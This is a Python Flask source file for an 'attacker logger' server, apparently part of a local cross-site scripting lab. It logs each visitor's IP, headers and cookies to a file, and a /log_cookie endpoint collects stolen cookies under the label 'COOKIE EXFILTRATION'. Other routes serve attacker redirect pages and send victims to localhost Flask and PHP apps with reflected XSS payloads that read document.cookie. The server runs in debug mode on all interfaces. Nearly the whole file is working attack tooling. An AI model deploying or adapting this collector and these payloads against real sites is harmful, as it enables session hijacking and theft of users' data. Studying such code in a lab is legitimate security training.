import flask
from flask import Flask, request, redirect, send_from_directory
import datetime
import os
import traceback

app = Flask(__name__)

# Absolute path for log file
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
LOG_FILE = os.path.join(BASE_DIR, "attacker_log.txt")

def safe_log(message):
    """
    Safely log messages to both console and file
    """
    try:
        timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
        full_log_message = f"[{timestamp}] {message}\n"
        
        # Print to console
        print(full_log_message)
        
        # Write to log file
        with open(LOG_FILE, "a+", encoding='utf-8') as log_file:
            log_file.write(full_log_message)
    except Exception as e:
        print(f"Error in logging: {e}")

def log_full_request_details(request):
    """
    Log comprehensive request details
    """
    try:
        # Collect all possible request information
        details = [
            f"Full URL: {request.url}",
            f"Method: {request.method}",
            f"IP: {request.remote_addr}",
            f"User-Agent: {request.headers.get('User-Agent', 'Unknown')}",
            f"Query String: {request.query_string.decode('utf-8') if request.query_string else 'No Query'}",
            f"Cookies: {dict(request.cookies)}",
            f"Headers: {dict(request.headers)}"
        ]
        
        full_log = "\n".join(details)
        safe_log(f"REQUEST DETAILS:\n{full_log}\n{'-'*50}")
    except Exception as e:
        safe_log(f"Error logging request details: {e}\n{traceback.format_exc()}")

@app.route("/")
def index():
    log_full_request_details(request)
    return """
    <html>
    <head><title>Attacker Logger</title></head>
    <body>
        <h2>Attacker logger server is running...</h2>
        <p>All victim requests are logged with detailed information.</p>
    </body>
    </html>
    """

@app.route("/log_cookie")
def log_cookie():
    """
    Explicitly log cookie information
    """
    try:
        cookie_data = request.args.get('cookie', 'No cookie data')
        safe_log(f"COOKIE EXFILTRATION: {cookie_data}")
        return "Cookie logged successfully"
    except Exception as e:
        safe_log(f"Error in cookie logging: {e}\n{traceback.format_exc()}")
        return "Error logging cookie", 500

@app.route("/attacker_redirect.html")
def serve_attacker_redirect():
    log_full_request_details(request)
    safe_log("Serving attacker_redirect.html")
    return send_from_directory(".", "attacker_redirect.html")

@app.route("/attacker_redirect_php.html")
def serve_attacker_redirect_php():
    log_full_request_details(request)
    safe_log("Serving attacker_redirect_php.html")
    return send_from_directory(".", "attacker_redirect_php.html")

@app.route("/redirect-to-flask")
def redirect_to_flask():
    log_full_request_details(request)
    return redirect("http://localhost:5000/?name=<script>alert(document.cookie)</script>")

@app.route("/redirect-to-php")
def redirect_to_php():
    log_full_request_details(request)
    return redirect("http://localhost:8000/vulnerable.php?name=<script>alert(document.cookie)</script>")

if __name__ == "__main__":
    # Ensure log file is writable at startup
    try:
        with open(LOG_FILE, "a+", encoding='utf-8') as f:
            f.write(f"\n{'='*50}\nServer Started: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n{'='*50}\n")
    except Exception as e:
        print(f"Error creating log file: {e}")
    
    app.run(host="0.0.0.0", port=8888, debug=True)